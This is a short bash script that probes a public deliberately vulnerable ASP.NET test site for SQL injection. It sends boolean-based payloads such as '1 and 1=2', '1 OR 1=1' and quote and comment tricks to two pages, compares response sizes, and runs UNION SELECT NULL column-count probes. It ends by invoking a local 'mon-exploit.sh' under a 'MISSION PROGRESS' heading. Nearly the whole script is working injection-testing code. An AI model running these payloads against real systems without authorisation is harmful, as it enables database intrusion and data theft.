set +e
U=http://testaspnet.vulnweb.com
echo "=== BASELINE: true vs false condition (readnews id) ==="
for p in "1" "1 and 1=1" "1 and 1=2" "1'" "1--" "1 OR 1=1"; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p")
  out=$(curl -s -w '|%{http_code}|%{size_download}' --max-time 20 "$U/readnews.aspx?id=$enc" 2>/dev/null)
  code=$(echo "$out" | awk -F'|' '{print $(NF-1)}')
  size=$(echo "$out" | awk -F'|' '{print $NF}')
  printf '  payload=%-12s code=%s size=%s\n' "$p" "$code" "$size"
done

echo
echo "=== comments.aspx ==="
for p in "1" "1 and 1=1" "1 and 1=2" "1'"; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p")
  size=$(curl -s -o /dev/null -w '%{size_download}' --max-time 20 "$U/comments.aspx?id=$enc" 2>/dev/null)
  printf '  payload=%-12s size=%s\n' "$p" "$size"
done

echo
echo "=== UNION probe on readnews ==="
for n in 1 2 3 4 5; do
  cols=$(python3 -c "print(','.join(['NULL']*$n))")
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "1 UNION SELECT $cols")
  size=$(curl -s -o /dev/null -w '%{size_download}' --max-time 25 "$U/readnews.aspx?id=$enc" 2>/dev/null)
  printf '  columns=%s size=%s\n' "$n" "$size"
done

echo
echo "=== MISSION PROGRESS ==="
bash /root/mon-exploit.sh 2>&1 | head -34
